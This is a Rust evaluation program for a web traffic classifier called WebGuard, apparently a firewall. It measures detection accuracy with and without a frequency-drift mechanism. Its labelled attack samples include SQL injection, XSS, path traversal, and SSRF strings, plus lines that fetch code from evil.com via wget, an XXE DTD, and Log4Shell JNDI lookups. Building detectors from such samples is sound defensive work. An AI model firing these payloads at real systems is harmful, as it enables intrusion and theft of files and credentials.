//! Frequency Drift Evaluation Binary
//!
//! Compares WebGuard classification performance WITH and WITHOUT frequency drift
//! by simulating the proxy learning loop in a controlled environment.
//!
//! Uses the AdvancedFeatureExtractor for BDH memory features (pure statistical
//! 32-dim features) and the EmbeddingLearner for n-gram-based threat scoring.
//! This mirrors the dual-signal architecture in proxy.rs where both statistical
//! features and learned embeddings contribute to the final classification.
//!
//! The evaluation simulates a realistic cold-start scenario where the system
//! encounters traffic before it has fully learned, creating traces with noisy
//! initial valence. Frequency drift should correct misclassified benign patterns
//! that repeat at high frequency.

use std::fs;
use std::io::Write;

use webguard::memory_engine::bdh_memory::{BdhMemory, EMBED_DIM};
use webguard::embedding_learner::EmbeddingLearner;
use webguard::semantic_normalizer::SemanticNormalizer;
use webguard::advanced_feature_extractor::AdvancedFeatureExtractor;
use webguard::config::Config;

// ============================================================================
// TEST DATA (copied from tests/webguard_evaluation.rs)
// ============================================================================

fn get_attack_samples() -> Vec<(&'static str, &'static str, f32)> {
    vec![
        ("sqli_basic", "GET /users?id=1' OR '1'='1", 1.0),
        ("sqli_union", "GET /search?q=1 UNION SELECT username,password FROM users--", 1.0),
        ("sqli_blind", "GET /product?id=1 AND 1=1--", 1.0),
        ("sqli_time", "GET /login?user=admin' AND SLEEP(5)--", 1.0),
        ("sqli_error", "GET /item?id=1' AND extractvalue(1,concat(0x7e,version()))--", 1.0),
        ("sqli_stacked", "GET /api?id=1; DROP TABLE users;--", 1.0),
        ("sqli_hex", "GET /user?id=0x31206f722031", 1.0),
        ("sqli_char", "GET /data?q=CHAR(39)+OR+CHAR(49)=CHAR(49)", 1.0),
        ("sqli_comment", "GET /items?cat=1'/**/OR/**/1=1--", 1.0),
        ("sqli_null", "GET /api/users?id=1' OR ''='", 1.0),
        ("sqli_having", "GET /products?cat=1' HAVING 1=1--", 1.0),
        ("sqli_order", "GET /list?sort=name; SELECT * FROM passwords--", 1.0),
        ("sqli_insert", "POST /register?user=admin'--&pass=x", 1.0),
        ("sqli_update", "POST /profile?name=x', admin='1' WHERE '1'='1", 1.0),
        ("xss_basic", "GET /search?q=<script>alert('xss')</script>", 1.0),
        ("xss_img", "GET /profile?name=<img src=x onerror=alert(1)>", 1.0),
        ("xss_svg", "GET /render?data=<svg onload=alert('xss')>", 1.0),
        ("xss_event", "GET /page?content=<div onmouseover=\"alert(1)\">", 1.0),
        ("xss_encoded", "GET /view?text=%3Cscript%3Ealert(1)%3C/script%3E", 1.0),
        ("xss_body", "GET /content?html=<body onload=alert('xss')>", 1.0),
        ("xss_iframe", "GET /embed?src=<iframe src=\"javascript:alert(1)\">", 1.0),
        ("xss_style", "GET /theme?css=<style>@import'javascript:alert(1)'</style>", 1.0),
        ("xss_input", "GET /form?field=<input onfocus=alert(1) autofocus>", 1.0),
        ("xss_marquee", "GET /news?ticker=<marquee onstart=alert(1)>", 1.0),
        ("xss_object", "GET /media?obj=<object data=\"javascript:alert(1)\">", 1.0),
        ("xss_base64", "GET /decode?data=PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==", 1.0),
        ("xss_unicode", "GET /text?q=\\u003cscript\\u003ealert(1)\\u003c/script\\u003e", 1.0),
        ("traversal_basic", "GET /files?path=../../../etc/passwd", 1.0),
        ("traversal_encoded", "GET /download?file=..%2F..%2F..%2Fetc%2Fpasswd", 1.0),
        ("traversal_double", "GET /read?doc=....//....//etc/shadow", 1.0),
        ("traversal_null", "GET /file?name=../../../etc/passwd%00.jpg", 1.0),
        ("traversal_utf8", "GET /doc?path=..%c0%af..%c0%af..%c0%afetc/passwd", 1.0),
        ("traversal_backslash", "GET /files?f=..\\..\\..\\windows\\system32\\config\\sam", 1.0),
        ("traversal_mixed", "GET /read?file=....//....\\\\etc/shadow", 1.0),
        ("traversal_absolute", "GET /view?path=/etc/passwd", 1.0),
        ("cmdi_basic", "GET /ping?host=127.0.0.1;cat /etc/passwd", 1.0),
        ("cmdi_pipe", "GET /exec?cmd=ls|cat /etc/passwd", 1.0),
        ("cmdi_backtick", "GET /run?command=`whoami`", 1.0),
        ("cmdi_newline", "GET /trace?host=127.0.0.1%0acat%20/etc/passwd", 1.0),
        ("cmdi_and", "GET /dns?lookup=google.com && cat /etc/shadow", 1.0),
        ("cmdi_or", "GET /check?url=x || wget http://evil.com/shell.sh", 1.0),
        ("cmdi_subshell", "GET /run?cmd=$(cat /etc/passwd)", 1.0),
        ("cmdi_env", "GET /exec?var=${IFS}cat${IFS}/etc/passwd", 1.0),
        ("ssrf_internal", "GET /fetch?url=http://169.254.169.254/latest/meta-data/", 1.0),
        ("ssrf_localhost", "GET /proxy?target=http://localhost:8080/admin", 1.0),
        ("ssrf_ipv6", "GET /fetch?url=http://[::1]:8080/admin", 1.0),
        ("ssrf_dns", "GET /load?url=http://localtest.me/internal", 1.0),
        ("ssrf_redirect", "GET /proxy?url=http://evil.com/redirect?to=http://localhost", 1.0),
        ("ssrf_file", "GET /fetch?url=file:///etc/passwd", 1.0),
        ("ssrf_gopher", "GET /proxy?url=gopher://localhost:6379/_*1%0d%0a", 1.0),
        ("xxe_basic", "POST /parse?xml=<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>", 1.0),
        ("xxe_param", "POST /xml?data=<!DOCTYPE foo [<!ENTITY % xxe SYSTEM \"http://evil.com/xxe.dtd\">%xxe;]>", 1.0),
        ("scanner_sqlmap", "GET /test?id=1 UA:sqlmap/1.4.7", 1.0),
        ("scanner_nikto", "GET /admin UA:Nikto/2.1.5", 1.0),
        ("scanner_dirb", "GET /.git/config UA:DirBuster-1.0", 1.0),
        ("scanner_nmap", "GET / UA:Nmap Scripting Engine", 1.0),
        ("scanner_burp", "GET /test?x=1 UA:Burp Suite", 1.0),
        ("scanner_acunetix", "GET /acunetix-wvs-test UA:Acunetix", 1.0),
        ("log4j_basic", "GET /api?search=${jndi:ldap://evil.com/a}", 1.0),
        ("log4j_nested", "GET /log?msg=${${lower:j}ndi:ldap://x.com/a}", 1.0),
        ("log4j_header", "GET / X-Api-Key:${jndi:rmi://evil.com/exploit}", 1.0),
        ("proto_basic", "POST /api?__proto__[admin]=true", 1.0),
        ("proto_constructor", "POST /merge?constructor[prototype][isAdmin]=1", 1.0),
    ]
}

fn get_benign_samples() -> Vec<(&'static str, &'static str, f32)> {
    vec![
        ("benign_home", "GET / HTTP/1.1", 0.0),
        ("benign_static", "GET /css/style.css HTTP/1.1", 0.0),
        ("benign_js", "GET /js/app.js HTTP/1.1", 0.0),
        ("benign_image", "GET /images/logo.png HTTP/1.1", 0.0),
        ("benign_api", "GET /api/v1/users HTTP/1.1", 0.0),
        ("benign_search", "GET /search?q=hello+world HTTP/1.1", 0.0),
        ("benign_login", "POST /login HTTP/1.1 username=john&password=secret", 0.0),
        ("benign_form", "POST /contact HTTP/1.1 name=John&email=john@example.com", 0.0),
        ("benign_json", "POST /api/data Content-Type:application/json {\"key\":\"value\"}", 0.0),
        ("benign_download", "GET /files/report.pdf HTTP/1.1", 0.0),
        ("benign_favicon", "GET /favicon.ico HTTP/1.1", 0.0),
        ("benign_robots", "GET /robots.txt HTTP/1.1", 0.0),
        ("benign_sitemap", "GET /sitemap.xml HTTP/1.1", 0.0),
        ("benign_manifest", "GET /manifest.json HTTP/1.1", 0.0),
        ("benign_font", "GET /fonts/opensans.woff2 HTTP/1.1", 0.0),
        ("benign_video", "GET /media/intro.mp4 HTTP/1.1", 0.0),
        ("benign_audio", "GET /audio/notification.mp3 HTTP/1.1", 0.0),
        ("benign_health", "GET /health HTTP/1.1", 0.0),
        ("benign_metrics", "GET /metrics HTTP/1.1", 0.0),
        ("benign_status", "GET /api/status HTTP/1.1", 0.0),
        ("benign_apostrophe", "GET /search?q=John's+Pizza HTTP/1.1", 0.0),
        ("benign_ampersand", "GET /search?q=Tom+%26+Jerry HTTP/1.1", 0.0),
        ("benign_equals", "GET /math?formula=2+2%3D4 HTTP/1.1", 0.0),
        ("benign_code", "GET /docs?lang=python&example=print('hello') HTTP/1.1", 0.0),
        ("benign_html", "GET /preview?text=%3Cb%3EBold%3C%2Fb%3E HTTP/1.1", 0.0),
        ("benign_sql_class", "GET /courses?title=Introduction+to+SQL HTTP/1.1", 0.0),
        ("benign_select_ui", "GET /ui/components?type=select HTTP/1.1", 0.0),
        ("benign_union_name", "GET /company?name=Western+Union HTTP/1.1", 0.0),
        ("benign_script_docs", "GET /docs?topic=shell+script+basics HTTP/1.1", 0.0),
        ("benign_alert_feature", "GET /settings?enable=email-alerts HTTP/1.1", 0.0),
        ("benign_admin_user", "GET /users?name=administrator HTTP/1.1", 0.0),
        ("benign_exec_officer", "GET /team?role=executive HTTP/1.1", 0.0),
        ("benign_drop_menu", "GET /ui?component=dropdown HTTP/1.1", 0.0),
        ("benign_rest_get", "GET /api/users/123 HTTP/1.1", 0.0),
        ("benign_rest_post", "POST /api/users HTTP/1.1 {\"name\":\"Alice\"}", 0.0),
        ("benign_rest_put", "PUT /api/users/123 HTTP/1.1 {\"name\":\"Bob\"}", 0.0),
        ("benign_rest_delete", "DELETE /api/users/123 HTTP/1.1", 0.0),
        ("benign_graphql", "POST /graphql HTTP/1.1 {\"query\":\"{users{id name}}\"}", 0.0),
        ("benign_webhook", "POST /webhooks/github HTTP/1.1 {\"event\":\"push\"}", 0.0),
        ("benign_oauth", "GET /oauth/callback?code=abc123&state=xyz HTTP/1.1", 0.0),
        ("benign_pagination", "GET /api/items?page=2&limit=20 HTTP/1.1", 0.0),
        ("benign_filter", "GET /api/products?category=electronics&price_lt=500 HTTP/1.1", 0.0),
        ("benign_sort", "GET /api/users?sort=created_at&order=desc HTTP/1.1", 0.0),
        ("benign_search_api", "GET /api/search?q=laptop+computer&in_stock=true HTTP/1.1", 0.0),
        ("benign_batch", "POST /api/batch HTTP/1.1 [{\"method\":\"GET\",\"path\":\"/users/1\"}]", 0.0),
        ("benign_ua_chrome", "GET /page UA:Mozilla/5.0 Chrome/120.0", 0.0),
        ("benign_ua_firefox", "GET /page UA:Mozilla/5.0 Firefox/121.0", 0.0),
        ("benign_ua_safari", "GET /page UA:Mozilla/5.0 Safari/605.1", 0.0),
        ("benign_ua_edge", "GET /page UA:Mozilla/5.0 Edg/120.0", 0.0),
        ("benign_ua_mobile", "GET /page UA:Mozilla/5.0 Mobile Safari/605.1", 0.0),
        ("benign_ua_android", "GET /page UA:Mozilla/5.0 Android Chrome/120.0", 0.0),
        ("benign_ua_ios", "GET /page UA:Mozilla/5.0 iPhone OS Safari", 0.0),
        ("benign_ua_bot", "GET /page UA:Googlebot/2.1", 0.0),
        ("benign_ua_curl", "GET /api/data UA:curl/7.68.0", 0.0),
        ("benign_ua_wget", "GET /files/data.zip UA:Wget/1.20.3", 0.0),
        ("benign_cart_add", "POST /cart/add HTTP/1.1 {\"product_id\":123,\"qty\":2}", 0.0),
        ("benign_checkout", "POST /checkout HTTP/1.1 {\"shipping\":\"express\"}", 0.0),
        ("benign_payment", "POST /payment/process HTTP/1.1 {\"method\":\"card\"}", 0.0),
        ("benign_order", "GET /orders/ORD-12345 HTTP/1.1", 0.0),
        ("benign_wishlist", "POST /wishlist/add HTTP/1.1 {\"item\":456}", 0.0),
    ]
}

fn get_high_frequency_benign() -> Vec<(&'static str, &'static str, f32)> {
    vec![
        ("hf_root", "GET / HTTP/1.1", 0.0),
        ("hf_status", "GET /api/status HTTP/1.1", 0.0),
        ("hf_favicon", "GET /favicon.ico HTTP/1.1", 0.0),
        ("hf_health", "GET /health HTTP/1.1", 0.0),
        ("hf_style", "GET /css/style.css HTTP/1.1", 0.0),
        ("hf_main_js", "GET /js/main.js HTTP/1.1", 0.0),
        ("hf_logo", "GET /images/logo.png HTTP/1.1", 0.0),
        ("hf_api_users", "GET /api/v1/users HTTP/1.1", 0.0),
    ]
}

// ============================================================================
// METRICS
// ============================================================================

#[derive(Debug, Clone)]
struct TrialMetrics {
    true_positives: u32,
    false_positives: u32,
    true_negatives: u32,
    false_negatives: u32,
    avg_benign_valence: f32,
    avg_threat_valence: f32,
    total_traces: usize,
    avg_benign_hit_count: f32,
    traces_with_positive_valence: u32,
    benign_traces_with_positive_valence: u32,
}

impl TrialMetrics {
    fn precision(&self) -> f32 {
        let denom = self.true_positives + self.false_positives;
        if denom == 0 { 0.0 } else { self.true_positives as f32 / denom as f32 }
    }

    fn recall(&self) -> f32 {
        let denom = self.true_positives + self.false_negatives;
        if denom == 0 { 0.0 } else { self.true_positives as f32 / denom as f32 }
    }

    fn f1(&self) -> f32 {
        let p = self.precision();
        let r = self.recall();
        if p + r == 0.0 { 0.0 } else { 2.0 * p * r / (p + r) }
    }

    fn false_positive_rate(&self) -> f32 {
        let denom = self.false_positives + self.true_negatives;
        if denom == 0 { 0.0 } else { self.false_positives as f32 / denom as f32 }
    }

    fn false_negative_rate(&self) -> f32 {
        let denom = self.false_negatives + self.true_positives;
        if denom == 0 { 0.0 } else { self.false_negatives as f32 / denom as f32 }
    }

    fn accuracy(&self) -> f32 {
        let total = self.true_positives + self.true_negatives
            + self.false_positives + self.false_negatives;
        if total == 0 { 0.0 } else {
            (self.true_positives + self.true_negatives) as f32 / total as f32
        }
    }
}

// ============================================================================
// CORE EVALUATION LOGIC
// ============================================================================

fn compute_bdh_features(
    request: &str,
    normalizer: &SemanticNormalizer,
    feature_extractor: &AdvancedFeatureExtractor,
) -> [f32; EMBED_DIM] {
    let normalized = normalizer.normalize(request.as_bytes());
    let normalized_str = String::from_utf8_lossy(&normalized);
    feature_extractor.extract_features(&normalized_str)
}

fn compute_threat_score(
    request: &str,
    normalizer: &SemanticNormalizer,
    embedding_learner: &EmbeddingLearner,
) -> f32 {
    let normalized = normalizer.normalize(request.as_bytes());
    let normalized_str = String::from_utf8_lossy(&normalized);
    let embedding = embedding_learner.embed(&normalized_str);
    embedding_learner.threat_score(&embedding)
}

fn compute_anomaly_score(
    request: &str,
    feature_extractor: &AdvancedFeatureExtractor,
) -> f32 {
    let stat_features = feature_extractor.extract_features(request);
    stat_features[30] * 0.6 + stat_features[31] * 0.4
}

/// Train on a single request (mirrors proxy.rs learn_from_request).
fn train_request(
    request: &str,
    is_threat: bool,
    gt_score: f32,
    drift_enabled: bool,
    bdh: &mut BdhMemory,
    normalizer: &SemanticNormalizer,
    embedding_learner: &mut EmbeddingLearner,
    feature_extractor: &AdvancedFeatureExtractor,
    config: &Config,
) {
    embedding_learner.learn(request, is_threat, if is_threat { 1.0 } else { -0.1 });

    let features = compute_bdh_features(request, normalizer, feature_extractor);
    let anomaly_score = compute_anomaly_score(request, feature_extractor);

    let reward: f32 = if is_threat { 0.5 } else { -0.1 };
    let valence_for_novel = if is_threat { gt_score } else { -0.1 };

    let max_sim = bdh.max_similarity(&features);
    if max_sim < config.tau_novel {
        bdh.add_trace(features, valence_for_novel);
    } else {
        let similar: Vec<(String, f32)> = bdh
            .retrieve_similar(&features, 3)
            .into_iter()
            .map(|(t, s)| (t.id.clone(), s))
            .collect();

        if drift_enabled {
            for (trace_id, sim) in &similar {
                if *sim >= config.tau_novel {
                    bdh.apply_frequency_drift(
                        trace_id,
                        anomaly_score,
                        config.freq_min_hits,
                        config.freq_max_drift,
                        config.freq_anomaly_gate,
                        config.freq_anomaly_alpha,
                    );
                }
            }
        }

        for (trace_id, sim) in similar {
            bdh.reward_update(&trace_id, reward * sim, config.eta);
        }
    }
}

/// Classify a request using combined score.
fn classify(
    request: &str,
    bdh: &BdhMemory,
    normalizer: &SemanticNormalizer,
    embedding_learner: &EmbeddingLearner,
    feature_extractor: &AdvancedFeatureExtractor,
) -> bool {
    let features = compute_bdh_features(request, normalizer, feature_extractor);
    let base_score = compute_threat_score(request, normalizer, embedding_learner);

    let sims = bdh.retrieve_similar(&features, 5);
    let memory_score = if !sims.is_empty() {
        let sum_val: f32 = sims.iter().map(|(t, s)| t.valence * s).sum();
        let sum_s: f32 = sims.iter().map(|(_, s)| *s).sum();
        if sum_s > 0.0 { sum_val / (sum_s + 1e-6) } else { base_score }
    } else {
        base_score
    };

    let combined = (base_score * 0.5 + memory_score * 0.5).clamp(0.0, 1.0);
    combined > 0.5
}

/// Run a trial with a specific benign repetition count.
fn run_trial_with_reps(drift_enabled: bool, benign_reps: u32) -> TrialMetrics {
    let mut bdh = BdhMemory::new();
    let normalizer = SemanticNormalizer::new();
    let mut embedding_learner = EmbeddingLearner::new();
    let feature_extractor = AdvancedFeatureExtractor::new();
    let config = Config::load_default();

    let attacks = get_attack_samples();
    let benign = get_benign_samples();
    let high_freq = get_high_frequency_benign();

    // Phase 1: Partial pre-training
    for &(_, request, gt_score) in attacks.iter() {
        embedding_learner.learn(request, gt_score > 0.5, 1.0);
    }
    for &(_, request, _) in benign.iter() {
        embedding_learner.learn(request, false, -0.1);
    }

    // Phase 2: Seed BDH memory with noisy initial valence
    for &(_, request, gt_score) in attacks.iter() {
        let features = compute_bdh_features(request, &normalizer, &feature_extractor);
        bdh.add_trace(features, gt_score);
    }
    let benign_trace_start = bdh.traces.len();
    for &(_, request, _) in benign.iter() {
        let features = compute_bdh_features(request, &normalizer, &feature_extractor);
        let threat_score = compute_threat_score(request, &normalizer, &embedding_learner);
        let valence = if threat_score > 0.5 { threat_score } else { -0.1 };
        bdh.add_trace(features, valence);
    }
    for &(_, request, _) in high_freq.iter() {
        let features = compute_bdh_features(request, &normalizer, &feature_extractor);
        let threat_score = compute_threat_score(request, &normalizer, &embedding_learner);
        let valence = if threat_score > 0.5 { threat_score } else { -0.1 };
        bdh.add_trace(features, valence);
    }

    // Phase 3: Continue learner training
    for _ in 0..4 {
        for &(_, request, gt_score) in attacks.iter() {
            embedding_learner.learn(request, gt_score > 0.5, 1.0);
        }
        for &(_, request, _) in benign.iter() {
            embedding_learner.learn(request, false, -0.1);
        }
    }

    // Phase 4: Simulated traffic
    let attack_reps_pattern = [2u32, 1, 3];
    for (idx, &(_, request, gt_score)) in attacks.iter().enumerate() {
        let reps = attack_reps_pattern[idx % attack_reps_pattern.len()];
        for _ in 0..reps {
            train_request(
                request, gt_score > 0.5, gt_score, drift_enabled,
                &mut bdh, &normalizer, &mut embedding_learner,
                &feature_extractor, &config,
            );
        }
    }

    for &(_, request, _) in benign.iter() {
        for _ in 0..benign_reps {
            train_request(
                request, false, 0.0, drift_enabled,
                &mut bdh, &normalizer, &mut embedding_learner,
                &feature_extractor, &config,
            );
        }
    }

    for &(_, request, _) in high_freq.iter() {
        for _ in 0..benign_reps {
            train_request(
                request, false, 0.0, drift_enabled,
                &mut bdh, &normalizer, &mut embedding_learner,
                &feature_extractor, &config,
            );
        }
    }

    // Evaluation
    let mut tp: u32 = 0;
    let mut fp: u32 = 0;
    let mut tn: u32 = 0;
    let mut fn_count: u32 = 0;

    for &(_, request, gt_score) in attacks.iter() {
        let predicted = classify(request, &bdh, &normalizer, &embedding_learner, &feature_extractor);
        let actual = gt_score > 0.5;
        match (predicted, actual) {
            (true, true) => tp += 1,
            (true, false) => fp += 1,
            (false, true) => fn_count += 1,
            (false, false) => tn += 1,
        }
    }

    for &(_, request, gt_score) in benign.iter() {
        let predicted = classify(request, &bdh, &normalizer, &embedding_learner, &feature_extractor);
        let actual = gt_score > 0.5;
        match (predicted, actual) {
            (true, true) => tp += 1,
            (true, false) => fp += 1,
            (false, true) => fn_count += 1,
            (false, false) => tn += 1,
        }
    }

    // Trace statistics
    let mut benign_valence_sum: f32 = 0.0;
    let mut benign_valence_count: u32 = 0;
    let mut threat_valence_sum: f32 = 0.0;
    let mut threat_valence_count: u32 = 0;
    let mut benign_hit_sum: u64 = 0;
    let mut benign_hit_n: u32 = 0;
    let mut positive_valence_count: u32 = 0;
    let mut benign_positive_valence_count: u32 = 0;

    for (idx, trace) in bdh.traces.iter().enumerate() {
        let is_seeded_benign = idx >= benign_trace_start;
        if trace.valence > 0.5 {
            threat_valence_sum += trace.valence;
            threat_valence_count += 1;
            positive_valence_count += 1;
            if is_seeded_benign { benign_positive_valence_count += 1; }
        } else {
            benign_valence_sum += trace.valence;
            benign_valence_count += 1;
            if trace.valence > 0.0 {
                positive_valence_count += 1;
                if is_seeded_benign { benign_positive_valence_count += 1; }
            }
        }
        if is_seeded_benign {
            benign_hit_sum += trace.hit_count;
            benign_hit_n += 1;
        }
    }

    TrialMetrics {
        true_positives: tp,
        false_positives: fp,
        true_negatives: tn,
        false_negatives: fn_count,
        avg_benign_valence: if benign_valence_count > 0 {
            benign_valence_sum / benign_valence_count as f32
        } else { 0.0 },
        avg_threat_valence: if threat_valence_count > 0 {
            threat_valence_sum / threat_valence_count as f32
        } else { 0.0 },
        total_traces: bdh.traces.len(),
        avg_benign_hit_count: if benign_hit_n > 0 {
            benign_hit_sum as f32 / benign_hit_n as f32
        } else { 0.0 },
        traces_with_positive_valence: positive_valence_count,
        benign_traces_with_positive_valence: benign_positive_valence_count,
    }
}

fn print_comparison(without: &TrialMetrics, with: &TrialMetrics, benign_reps: u32) {
    let dp = with.precision() - without.precision();
    let dr = with.recall() - without.recall();
    let df = with.f1() - without.f1();
    let dfpr = with.false_positive_rate() - without.false_positive_rate();
    let dfnr = with.false_negative_rate() - without.false_negative_rate();
    let da = with.accuracy() - without.accuracy();

    println!();
    println!("{}", "=".repeat(66));
    println!("  {}x BENIGN REPETITIONS", benign_reps);
    println!("{}", "=".repeat(66));
    println!(
        "{:<30}{:>13}{:>13}{:>10}",
        "", "WITHOUT DRIFT", "WITH DRIFT", "DELTA"
    );
    println!("{}", "-".repeat(66));
    println!("{:<30}{:>13.4}{:>13.4}{:>+10.1}%", "Precision", without.precision(), with.precision(), dp * 100.0);
    println!("{:<30}{:>13.4}{:>13.4}{:>+10.1}%", "Recall", without.recall(), with.recall(), dr * 100.0);
    println!("{:<30}{:>13.4}{:>13.4}{:>+10.1}%", "F1 Score", without.f1(), with.f1(), df * 100.0);
    println!("{:<30}{:>12.2}%{:>12.2}%{:>+10.1}%", "False Positive Rate", without.false_positive_rate() * 100.0, with.false_positive_rate() * 100.0, dfpr * 100.0);
    println!("{:<30}{:>12.2}%{:>12.2}%{:>+10.1}%", "False Negative Rate", without.false_negative_rate() * 100.0, with.false_negative_rate() * 100.0, dfnr * 100.0);
    println!("{:<30}{:>12.2}%{:>12.2}%{:>+10.1}%", "Accuracy", without.accuracy() * 100.0, with.accuracy() * 100.0, da * 100.0);
    println!("{}", "-".repeat(66));
    println!("{:<30}{:>13.4}{:>13.4}", "Avg Benign Trace Valence", without.avg_benign_valence, with.avg_benign_valence);
    println!("{:<30}{:>13.4}{:>13.4}", "Avg Threat Trace Valence", without.avg_threat_valence, with.avg_threat_valence);
    println!("{:<30}{:>13}{:>13}", "Benign w/ Positive Valence", without.benign_traces_with_positive_valence, with.benign_traces_with_positive_valence);
    println!("{:<30}{:>13.1}{:>13.1}", "Avg Hit Count (benign)", without.avg_benign_hit_count, with.avg_benign_hit_count);

    // Verdict
    let drift_improved_class = df > 0.001 || dfpr < -0.001;
    let drift_improved_valence = with.avg_benign_valence < without.avg_benign_valence;
    let fewer_fp = with.benign_traces_with_positive_valence < without.benign_traces_with_positive_valence;

    println!();
    if drift_improved_class {
        println!("  VERDICT: Drift IMPROVED classification (F1 {:+.4}, FPR {:+.2}%)", df, dfpr * 100.0);
    } else if drift_improved_valence || fewer_fp {
        print!("  VERDICT: Drift improved trace quality");
        if fewer_fp {
            print!(
                " (misclassified benign: {} -> {})",
                without.benign_traces_with_positive_valence,
                with.benign_traces_with_positive_valence,
            );
        }
        println!();
        println!(
            "    Benign valence: {:.4} -> {:.4} ({:+.4})",
            without.avg_benign_valence, with.avg_benign_valence,
            with.avg_benign_valence - without.avg_benign_valence,
        );
    } else {
        println!("  VERDICT: No measurable improvement at this volume");
    }
}

// ============================================================================
// MAIN
// ============================================================================

fn main() {
    let volumes: Vec<u32> = vec![50, 200, 500];

    println!("FREQUENCY DRIFT EVALUATION");
    println!("Cold-start simulation: noisy learner + repeated benign traffic");
    println!("Attack samples: 63 (1-3x each) | Benign samples: 68 (Nx each)");

    let csv_dir = "tests/results";
    fs::create_dir_all(csv_dir).expect("create tests/results");
    let csv_path = format!("{}/frequency_drift_comparison.csv", csv_dir);
    let mut csv = fs::File::create(&csv_path).expect("create CSV");
    writeln!(csv, "benign_reps,metric,without_drift,with_drift,delta").unwrap();

    for &reps in &volumes {
        eprint!("  {}x: without...", reps);
        let without = run_trial_with_reps(false, reps);
        eprint!(" with...");
        let with = run_trial_with_reps(true, reps);
        eprintln!(" done");

        print_comparison(&without, &with, reps);

        let dp = with.precision() - without.precision();
        let dr = with.recall() - without.recall();
        let df = with.f1() - without.f1();
        let dfpr = with.false_positive_rate() - without.false_positive_rate();
        let dfnr = with.false_negative_rate() - without.false_negative_rate();
        let da = with.accuracy() - without.accuracy();
        writeln!(csv, "{},precision,{:.6},{:.6},{:+.6}", reps, without.precision(), with.precision(), dp).unwrap();
        writeln!(csv, "{},recall,{:.6},{:.6},{:+.6}", reps, without.recall(), with.recall(), dr).unwrap();
        writeln!(csv, "{},f1_score,{:.6},{:.6},{:+.6}", reps, without.f1(), with.f1(), df).unwrap();
        writeln!(csv, "{},false_positive_rate,{:.6},{:.6},{:+.6}", reps, without.false_positive_rate(), with.false_positive_rate(), dfpr).unwrap();
        writeln!(csv, "{},false_negative_rate,{:.6},{:.6},{:+.6}", reps, without.false_negative_rate(), with.false_negative_rate(), dfnr).unwrap();
        writeln!(csv, "{},accuracy,{:.6},{:.6},{:+.6}", reps, without.accuracy(), with.accuracy(), da).unwrap();
        writeln!(csv, "{},avg_benign_valence,{:.6},{:.6},{:+.6}", reps, without.avg_benign_valence, with.avg_benign_valence, with.avg_benign_valence - without.avg_benign_valence).unwrap();
        writeln!(csv, "{},avg_threat_valence,{:.6},{:.6},{:+.6}", reps, without.avg_threat_valence, with.avg_threat_valence, with.avg_threat_valence - without.avg_threat_valence).unwrap();
        writeln!(csv, "{},benign_positive_valence,{},{},{}", reps, without.benign_traces_with_positive_valence, with.benign_traces_with_positive_valence, with.benign_traces_with_positive_valence as i32 - without.benign_traces_with_positive_valence as i32).unwrap();
        writeln!(csv, "{},avg_benign_hit_count,{:.2},{:.2},{:+.2}", reps, without.avg_benign_hit_count, with.avg_benign_hit_count, with.avg_benign_hit_count - without.avg_benign_hit_count).unwrap();
    }

    println!();
    println!("CSV: {}", csv_path);
}
